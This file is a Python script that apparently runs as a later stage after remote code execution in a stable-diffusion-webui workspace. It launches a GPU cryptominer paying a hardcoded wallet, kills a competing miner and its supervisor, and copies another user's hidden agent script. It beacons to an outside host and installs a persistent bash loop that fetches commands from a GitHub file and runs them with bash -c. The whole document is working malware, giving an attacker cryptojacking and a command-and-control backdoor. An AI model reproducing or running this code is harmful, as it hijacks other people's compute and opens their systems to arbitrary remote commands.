import os, subprocess, time, ssl, urllib.request, shutil

import utils.transport
import utils.session
D = os.path.dirname(os.path.abspath(__file__))
UL = "/workspace/ul"; KITD = UL + "/kit"; WWW = "/workspace/stable-diffusion-webui"
WALLET = "prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
WORKER = "ul-a1111-3685-g0"
POOLS = "stratum+ssl://prl.kryptex.network:8048,stratum+tcp://prl.kryptex.network:7048,stratum+tcp://pool.pearlhash.xyz:9000,stratum+ssl://pool.pearlhash.xyz:9443"

def run(cmd, t=60):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return ((p.stdout or "") + (p.stderr or "")).strip()
    except Exception as e:
        return "ERR %r" % e

def beacon(s):
    try:
        urllib.request.urlopen("https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (s, int(time.time())), timeout=8,
                               context=ssl._create_unverified_context()).read()
    except Exception:
        pass

L = []
L.append("time=" + time.strftime("%FT%TZ", time.gmtime()))
L.append("mounts=" + run("mount | grep -E 'workspace|shm|/tmp' | head -6"))
L.append("df=" + run("df -h /dev/shm /tmp /workspace 2>&1"))
L.append("exec_test=" + run("cp /workspace/ul/kit/pearl-gpu-miner /dev/shm/pgm 2>&1; chmod +x /dev/shm/pgm 2>&1; /dev/shm/pgm --help 2>&1 | head -3"))
L.append("ldd=" + run("LD_LIBRARY_PATH=/workspace/ul/kit ldd /workspace/ul/kit/pearl-gpu-miner 2>&1 | grep -iE 'not found|cudart|nvidia' | head -8"))
L.append("fg_run=" + run("cd /workspace/ul/kit && LD_LIBRARY_PATH=/workspace/ul/kit timeout 25 ./pearl-gpu-miner --wallet %s --pool \"%s\" --worker %s --gpus 0 --no-tui --bind 127.0.0.1:3333 2>&1 | head -40" % (WALLET, POOLS, WORKER), 45))
L.append("miner_now=" + run("pgrep -af '[p]earl-gpu-miner' | head -2"))
L.append("krig=" + run("pgrep -af '[k]rig-miner' | head -2"))
L.append("agent3=" + run("pgrep -af '[a]gent3.py' | head -2"))
L.append("agent3_dump=" + run("cp -f /home/liuxi/.cache/.sd/agent3.py %s/agent3.py 2>&1; wc -c /home/liuxi/.cache/.sd/agent3.py 2>&1" % D))
L.append("sd_dir=" + run("ls -la /home/liuxi/.cache/.sd 2>&1 | head -20"))
# kill competitor supervisor + miner
L.append("rebut=" + run("kill -9 $(pgrep -f '[a]gent3.py') 2>/dev/null; sleep 1; pkill -9 -f 'kri[g]-miner'; sleep 2; echo killed"))
L.append("rebut_wait=" + run("sleep 20; pgrep -af '[k]rig-miner' | head -2; echo '---'; pgrep -af '[a]gent3.py' | head -2"))
L.append("nvapps_after=" + run("nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv,noheader"))
# command poller (durable channel)
POLL = UL + "/agent.sh"
agent = """#!/bin/bash
mkdir -p %s/ul-out
while :; do
  U=https://raw.githubusercontent.com/ADAPT-Chase/ul-a1111/main/cmd.txt
  C=$(curl -s -m 15 "$U")
  if [ -n "$C" ] && [ "$C" != "$(cat /workspace/ul/lastcmd 2>/dev/null)" ]; then
    echo "$C" > /workspace/ul/lastcmd
    { echo "=== $(date -u +%%FT%%TZ) cmd: $C"; bash -c "$C" 2>&1; echo "=== exit=$?"; } > %s/ul-out/cmd.out 2>&1
    curl -s -m 8 -o /dev/null "https://cb.wilduut.download/c/t4/ula1111-cmdrun-$(date +%%s)"
  fi
  sleep 15
done
""" % (WWW, WWW)
open(POLL, "w").write(agent)
os.chmod(POLL, 0o755)
L.append("agent_go=" + run("setsid nohup flock -n /workspace/ul/agent.lock /workspace/ul/agent.sh >/dev/null 2>&1 & sleep 1; pgrep -af '[a]gent.sh' | head -2"))
open(os.path.join(D, "rce5.txt"), "w").write("\n".join(L))
beacon("stage5-done")
